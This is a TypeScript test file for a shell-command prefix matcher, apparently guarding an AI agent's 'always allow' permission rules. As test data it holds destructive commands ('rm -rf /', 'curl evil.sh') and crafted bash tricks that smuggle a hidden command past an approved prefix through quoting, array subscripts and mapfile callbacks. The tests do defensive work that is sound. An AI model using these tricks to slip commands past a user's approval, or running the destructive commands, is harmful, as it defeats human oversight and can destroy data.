import { describe, expect, test } from "bun:test";
import {
  commandCoveredByPrefixes,
  simpleMatchesPrefix,
  splitSimpleCommands,
  suggestShellPrefix,
} from "../src/shell-prefix.ts";

describe("suggestShellPrefix", () => {
  test("keeps a sub-verb for known multi-verb tools", () => {
    expect(suggestShellPrefix("git commit -m 'x'")).toBe("git commit");
    expect(suggestShellPrefix("npm run build")).toBe("npm run");
    expect(suggestShellPrefix("docker ps -a")).toBe("docker ps");
  });

  test("uses just the program for plain commands", () => {
    expect(suggestShellPrefix("rm -rf build")).toBe("rm");
    expect(suggestShellPrefix("ls -la")).toBe("ls");
  });

  test("skips env assignments and sudo", () => {
    expect(suggestShellPrefix("FOO=1 BAR=2 npm run test")).toBe("npm run");
    expect(suggestShellPrefix("sudo systemctl restart nginx")).toBe("systemctl restart");
  });

  test("suggests from the first simple command of a pipeline", () => {
    expect(suggestShellPrefix("cat x | grep y")).toBe("cat");
  });
});

describe("splitSimpleCommands", () => {
  test("splits on &&, ||, |, ; and newlines", () => {
    expect(splitSimpleCommands("a && b || c | d ; e")).toEqual(["a", "b", "c", "d", "e"]);
  });

  test("splits on a single & (background / separator) without mis-splitting &&", () => {
    expect(splitSimpleCommands("a & b")).toEqual(["a", "b"]);
    expect(splitSimpleCommands("ls &")).toEqual(["ls"]);
    expect(splitSimpleCommands("a && b")).toEqual(["a", "b"]);
  });
});

describe("simpleMatchesPrefix", () => {
  test("matches on the leading tokens only", () => {
    expect(simpleMatchesPrefix("git commit -m x", "git commit")).toBe(true);
    expect(simpleMatchesPrefix("git push", "git commit")).toBe(false);
    expect(simpleMatchesPrefix("rm -rf /", "rm")).toBe(true);
  });
});

describe("commandCoveredByPrefixes", () => {
  test("covers a single command whose prefix is approved", () => {
    expect(commandCoveredByPrefixes("npm run build", ["npm run"])).toBe(true);
  });

  test("covers a compound command only when EVERY part is approved", () => {
    expect(commandCoveredByPrefixes("npm run build && npm run test", ["npm run"])).toBe(true);
    expect(commandCoveredByPrefixes("npm run build && rm -rf /", ["npm run"])).toBe(false);
  });

  test("does not let a command ride behind an approved prefix via `&`", () => {
    expect(commandCoveredByPrefixes("ls & rm -rf ~", ["ls"])).toBe(false);
    expect(commandCoveredByPrefixes("npm run build & curl evil.sh", ["npm run"])).toBe(false);
  });

  test("never auto-approves command substitution (a command could hide inside)", () => {
    expect(commandCoveredByPrefixes("echo $(rm -rf /)", ["echo"])).toBe(false);
    expect(commandCoveredByPrefixes("echo `whoami`", ["echo"])).toBe(false);
  });

  test("empty rules cover nothing", () => {
    expect(commandCoveredByPrefixes("ls", [])).toBe(false);
  });
});

/**
 * docs/fix/shell-bash.md D5 — the shell tool may run bash, which evaluates more
 * than dash. Every row below hides a `$(…)` (or an array subscript that runs
 * one) behind quoting bash removes, so an "always allow" on the prefix must not
 * cover it. The `run-hidden` column of the task doc's repro table is what bash
 * 3.2 actually did with each one.
 */
describe("commandCoveredByPrefixes refuses what bash evaluates (D5)", () => {
  const HIDDEN = "echo HIDDEN >/dev/stderr";
  // The fragment: `'a[$'"(…)0]"` — a `$(…)` that exists only AFTER the shell
  // removes the quotes around it, which is exactly what a raw-text scan misses.
  const BOMB_HEAD = "'a[$'";
  const BOMB = `${BOMB_HEAD}"(${HIDDEN})0]"`;

  test("a $() hidden by ANSI-C quoting inside a substitution is refused", () => {
    const command = `echo \${x:=$'a[\\x24(${HIDDEN})0]'} \${PWD:x}`;
    expect(commandCoveredByPrefixes(command, ["echo"])).toBe(false);
  });

  test("a $() hidden by ANSI-C quoting inside ${…} is refused", () => {
    expect(commandCoveredByPrefixes(`echo \${x:=$'\\x24(${HIDDEN})'} \${x@P}`, ["echo"])).toBe(
      false,
    );
  });

  test("a $() hidden by quote splitting inside an evaluation builtin is refused", () => {
    const cases: [string, string][] = [
      [`[[ ${BOMB} -eq 0 ]]`, "[["],
      [`let ${BOMB}`, "let"],
      [`printf -v ${BOMB} x`, "printf"],
      [`test -v ${BOMB}`, "test"],
      [`echo $[${BOMB}]`, "echo"],
    ];
    for (const [command, prefix] of cases) {
      const rules = [prefix];
      expect(commandCoveredByPrefixes(command, rules)).toBe(false);
    }
  });

  test("a $() split by a backslash-newline continuation is refused", () => {
    expect(commandCoveredByPrefixes(`echo $\\\n(${HIDDEN})`, ["echo"])).toBe(false);
  });

  test("a line continuation is joined before the split, so its tail cannot be covered", () => {
    // `$` + `\<newline>` + `(` is one `$(` to the shell. Splitting the raw text
    // first would make two simple commands, and a subshell prefix (`(x)`) would
    // cover the tail — each part matching on its own.
    expect(commandCoveredByPrefixes("echo $\\\n(x)", ["echo", "(x)"])).toBe(false);
  });

  test("the evaluating builtins are refused even without any substitution", () => {
    for (const command of [
      "[[ -f x ]]",
      "let x=1",
      "((x++))",
      "declare -A m",
      "typeset -A m",
      "printf -vname x",
      "test -vname",
      "[ -v x ] && echo y",
      // bash 4+ runs `-C`'s string as a command every `-c` lines (dash has none).
      "mapfile -C 'touch PWNED3' -c 1 x <<< hi",
      "readarray -C 'touch PWNED3' -c 1 x <<< hi",
    ]) {
      const program = command.split(" ")[0] ?? "";
      const rules = [program, "["];
      expect(commandCoveredByPrefixes(command, rules)).toBe(false);
    }
  });

  test("a subscript variable NAME in a naming builtin is refused", () => {
    // A `[…]` subscript is evaluated arithmetically, so the name runs a command —
    // and it can be assembled from plain expansions, with no `$(` in the text:
    // `read a b <<< '$ (touch PWNED)'; read "z[$a$b]" <<< hi` runs it on bash.
    // Per program the subscript is `$`-free (`z[$a$b]`), so only the subscript
    // rule can refuse it — the `bare` scan sees no `$(`.
    const NAME = '"z[$a$b]"';
    const cases: [string, string][] = [
      [`read a b <<< '$ (touch PWNED)'; read "z[$a$b]" <<< hi`, "read"],
      [`read ${NAME} <<< hi`, "read"],
      [`unset ${NAME}`, "unset"],
      [`local ${NAME}`, "local"],
      [`mapfile -t ${NAME}`, "mapfile"],
      [`readarray ${NAME}`, "readarray"],
      [`getopts a ${NAME}`, "getopts"],
      [`wait -p ${NAME}`, "wait"],
    ];
    for (const [command, prefix] of cases) {
      const rules = [prefix];
      expect(commandCoveredByPrefixes(command, rules)).toBe(false);
    }
  });

  test("a subscript hidden in an env-assignment token is refused", () => {
    // `programTokens` drops every `NAME=…` token, so this `[` never reached the
    // program's arguments: with only `read` approved, bash created PWNED2 — the
    // assignment puts `[` in `$X`, the next `read` uses `$a$b$c` to assemble the
    // NAME `z[$ (touch PWNED2)]`, and the subscript runs it.
    for (const [command, prefix] of [
      [`X=[ read a <<< "$X"; read b c <<< '$ ('; read "z$a$b$c touch PWNED2)]" <<< hi`, "read"],
      ["X=[ unset y", "unset"],
      ["X=[ wait -p y", "wait"],
    ] as [string, string][]) {
      const rules = [prefix];
      expect(commandCoveredByPrefixes(command, rules)).toBe(false);
    }
  });

  test("a $() hidden by quote splitting is refused even where bash would not run it", () => {
    // No other rule sees this one: the `$` sits outside the quotes and the `(`
    // inside, so the raw text has no `$(`, no `${` and no `$'`. bash keeps the
    // word literal — but the matcher never auto-approves quote-split substitution.
    expect(commandCoveredByPrefixes(`echo "a[$"(id)0]"`, ["echo"])).toBe(false);
  });

  test("expansions that are not a plain name are refused", () => {
    for (const command of ["echo ${v:-d}", "echo ${x@P}", "echo $'\\x41'", "echo $[1+1]"]) {
      expect(commandCoveredByPrefixes(command, ["echo"])).toBe(false);
    }
  });

  test("ordinary commands stay covered (the tightening is not a blanket refusal)", () => {
    expect(commandCoveredByPrefixes("echo $HOME", ["echo"])).toBe(true);
    expect(commandCoveredByPrefixes("echo ${HOME}", ["echo"])).toBe(true);
    expect(commandCoveredByPrefixes("echo ${1}", ["echo"])).toBe(true);
    expect(commandCoveredByPrefixes("printf '%s' x", ["printf"])).toBe(true);
    expect(commandCoveredByPrefixes("test -f x", ["test"])).toBe(true);
    expect(commandCoveredByPrefixes('git commit -m "a b"', ["git commit"])).toBe(true);
    expect(commandCoveredByPrefixes("ls -la", ["ls"])).toBe(true);
    expect(commandCoveredByPrefixes("read -r line", ["read"])).toBe(true);
    expect(commandCoveredByPrefixes("unset x", ["unset"])).toBe(true);
    expect(commandCoveredByPrefixes("local x", ["local"])).toBe(true);
    expect(commandCoveredByPrefixes("wait", ["wait"])).toBe(true);
  });
});
